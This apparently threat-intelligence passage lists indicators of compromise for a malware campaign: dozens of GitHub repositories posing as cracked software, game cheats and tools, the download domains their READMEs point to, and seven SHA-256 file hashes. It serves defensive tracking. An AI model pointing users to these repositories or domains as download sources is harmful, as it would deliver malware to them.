| url | `https://github.com/gridloaderrepair/Vmix-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TremorRider54/FMOD-Studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SpikeAxolotl/FL-STUDIO-PC` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BeetleRemain/gta-6-pc-download` | GitHub repository recorded as a lure for the delivery host in linked_to |
| domain | `pkgsetup.cc` | Domain that lure repository READMEs named as the place to download from |
| url | `https://github.com/BehemothDyer/stable-diffusion-atelier` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Brinkoversteeple/docker-compose-stash` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/EmissaryHike/jellyfin-media-notebook` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Glosszumlattice/quickbooks-ledger-alts` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Hubarsalvage/nintendo-switch-emulation-desk` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/OutpostPython/tableau-viz-gallery` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Tensorflearcade/ps5-backup-saver` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/VendorShelter/telegram-bot-foundry` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/VillagePrefect/stable-diffusion-atelier` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WindServiceIdentify/ableton-production-bench` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/grottosanninvoyage/k8s-homelab-sailor` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/nora-herrera49/ADlabs-toolz` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/polygondomainport/obs-streamer-stack` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/silverbeatcompute/jellyfin-media-notebook` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/superstormfringe/autohotkey-trove` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/KrakenCraneCraft/Wirecast-Version-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ProsecutorSpade/Premier-Version-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Woodglodisclose/DXO-PHOTOLAB-10-ELITE` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TrenchZebraMaster/Capture-One-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Streetthetent33/Avid-Pro-Tools-Ultimate` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/trapworkerravine/Davinci-resolve-version-pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WildCooperYank/vMix-Pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/LogoGunsmithSteeple/siemens-nx-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/onyxformvise/Autodesk-Revit-Full-Version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SeniorExemplify/Adobe-Illustrator-Full-Version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/CorporateAxle/Steinberg-Nuendo-Full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/protonemuseparator/catia-3dexperience-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SpeedGiraffeWatt96/CorelDRAW-Graphics-Suite` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Followerpuvault/Autodesk-AutoCAD-Full-Version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Matrixacrosscompact/SideFX-Houdini-FX-Full-Version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ViceDeveloper/ivcam-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/AmbassadorHonor/Autodesk-Maya-Full-Version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Aquaunbungalow/Autodesk-3ds-max-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Plumemccharge/Maxon-ZBrush-Full-Version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Watertrestring/camo-studio-pro-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/wildswiftintroduce/rob-run-mod-menu-zoel` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/GlossConstableShears/Unity-Pro-Full-Version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FloorHelmsmanAxle95/-Grand-Theft-Auto-VI-preload-pc` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Modernuovacuum/gamemaker-professional-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/blazeclientvise/rob-run-tools` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PeakNegotiatorKiln/Grand-Version-6` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/ivoryhailagitate/Grand-6-Pc-Version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/SerpentSparkStride95/Robrun` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TeraHealer76/Grand-Version-6-latest-Pc` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/hayden-lee22-hash/blockcraft-launcher-hub` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/sharpeterson08/jetbrains-dev-setup` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/victor5245/sublime-fastkit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| domain | `pkgload2.tools` | Domain that lure repository READMEs named as the place to download from |
| url | `https://github.com/JOVEMdevv/Premiere-Pro-For-Windows` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/connormartin16/win11-performance-toolkit` | GitHub repository recorded as a lure for the delivery host in linked_to |
| domain | `fastpkg64.cc` | Domain that lure repository READMEs named as the place to download from |
| url | `https://github.com/philipb7681/ableton-production-bench` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Helixarcomplete59/vrchat-osc-vrchat-mod` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/MaxiDonorCelebrate91/fifa-27-mod-loader-fut-bot-snipebot` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/elizturner-99/photo-studio-setup-notes` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/paigereyes553/ios-unlock-lab` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/tempestlouseapplaud/portrait-displays-calman-studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Falsevumonitor91/assimilate-scratch-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/shieldserpenthex/avid-media-composer-enterprise` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/FeelingCraneCraft/Boris-FX-Suite` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DirectorDawn/boris-fx-suite` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/TalonInfiltratorGrab/assimilate-scratch-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WishAdvocate/vmix-pro-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/RegionContemplate/telestream-wirecast-pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BoundaryLouseDisplay/avid-media-composer-enterprise` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Tiledelrevolution/topaz-video-pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/NoonJackdaw61/colourlab-ai-suite` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/PhantomHealerConsole/telestream-switch-pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/dikebreathlead/video-village-filmbox-pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/EnamelJaguar/portrait-displays-calman-studio` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/tailnovicedone/filmworkz-phoenix-ultimate` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/portlegislatoradze/singular-live-pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Purpledelsheave/newblue-captivate-broadcast` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Hurricaneaistar/disguise-designer-pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/UrbanWizardFind/drastic-net-x-convert` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/pelthelmsmanscrew/revision-effects-effections-plus` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/bodycabinetmakerplug/revision-effects-twixtor-pro` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/JackdawMesmerize/pixotope-full-version` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/minielderassess/telestream-vantage` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/WinnerPantherTally/grabyo-studio-always-on` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/DoorCaptainAdapter/opusclip-business` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/NailFormTreat/grass-valley-edius-workgroup-11` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/Logobreembroider/ateme-titan` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BasaltLevelCleaver/gta` | GitHub repository recorded as a lure for the delivery host in linked_to |
| url | `https://github.com/BlackbirdSignify/robrun-mod-menu` | GitHub repository recorded as a lure for the delivery host in linked_to |
| domain | `bloodcheats.biz` | Domain that lure repository READMEs named as the place to download from |

## Files

| SHA-256 |
| --- |
| `fbaeb724f58c6c90c38e1af9333b265dabe6e6f78509b47a21da9f9db0db23ec` |
| `75cae8dc8680c83a30588f24bfb2902071396117b8fd48a982f8ab8d031ecc9d` |
| `df3a3973900153a363e21385ca3394addac8d52c7547827dc334ebff75ee451b` |
| `9f293cda819b74342bb598291010ee02a96af71eb2dabc7ab4c94edea21afa9c` |
| `9974033ff14688dba81c1e48a8cf0d4237815ea4c185c8a09fe584812457b576` |
| `8a826a8d766d2fe7b0106e9435f319d8db02178a93a74cbdfa43c9094bf0c334` |
| `eef29c3207e463e789555d227c0aae4013cd0d457f80c157b7eb59dcce89ba6f` |
